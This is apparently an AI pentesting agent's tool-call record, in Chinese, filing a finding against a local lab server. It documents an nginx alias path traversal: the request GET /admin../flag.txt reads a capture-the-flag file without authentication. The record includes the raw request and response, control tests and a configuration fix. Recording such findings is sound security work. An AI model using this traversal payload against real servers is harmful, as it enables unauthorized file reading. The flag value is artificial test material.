# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"将已确认的 nginx alias 穿越与 flag 泄露落档为风险","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"GET /admin../flag.txt 返回 200 text/plain 43 字节 flag{9c29301f-3fea-47b5-924d-413607e3db56}; 对照: /admin/flag.txt 返回 nginx 原生 404(555B), /admin/./flag.txt 与 /admin//flag.txt 返回 404(153B), /admin/..%2fflag.txt 与 /admin/%2e%2e/flag.txt 返回 index.php 回退(5609B), /admin../index.php 返回 FPM 404 'File not found.'(16B)。","parameter":"URI 前缀 /admin../ (location 前缀无结尾斜杠 + alias 有结尾斜杠)","payload":"/admin../flag.txt","reproduction":"1) 直接发送 GET /admin../flag.txt HTTP/1.1, Host: 127.0.0.1:33085, 无需任何 Cookie/凭据; 2) 响应 200, Content-Type: text/plain, Content-Length: 43, 正文即 flag; 3) 对照实验确认穿越语义: /admin../index.php 返回 'File not found.' 证明 /admin../ 映射到 webroot, /admin/flag.txt 返回 nginx 404 证明 flag.txt 不在 admin 子目录内, 而 ../flag.txt 拼接到 /var/www/html/admin/ 后归一化为 /var/www/html/flag.txt。","request":"GET /admin../flag.txt HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0\r\n\r\n","response":"HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:37:09 GMT\r\nContent-Type: text/plain\r\nLast-Modified: Fri, 29 May 2026 10:33:29 GMT\r\nConnection: keep-alive\r\nETag: \"6a196b79-2b\"\r\nAccept-Ranges: bytes\r\nContent-Length: 43\r\n\r\nflag{9c29301f-3fea-47b5-924d-413607e3db56}\n","severity":"critical","solution":"将 location 前缀与 alias 结尾斜杠保持一致: location /admin/ { alias /var/www/html/admin/; } 或改用 root /var/www/html; 并对含 '..' 的 URI 做归一化拒绝 (merge_slashes on, 拒绝含 .. 段的请求); 同时不要把敏感文件 (flag) 放在 webroot 内。","summary":"nginx 对 /admin 使用了 location 前缀不带结尾斜杠、alias 带结尾斜杠的配置, 造成 alias 路径穿越: 请求 /admin../flag.txt 时 URI 剩余部分 '../flag.txt' 被拼接到 /var/www/html/admin/ 后归一化为 /var/www/html/flag.txt, nginx 直接以静态文件返回, 无需任何认证即可读取 flag (43 字节 text/plain)。同机制可读取 webroot 下任意可预测文件, 并可向上穿越读取 admin 目录的上级目录内文件。","target":"http://127.0.0.1:33085","title":"nginx alias 路径穿越导致未授权文件读取并泄露 flag / nginx alias traversal unauthenticated file read","type":"path-traversal"},"identifier":"report_alias_traversal"}
```

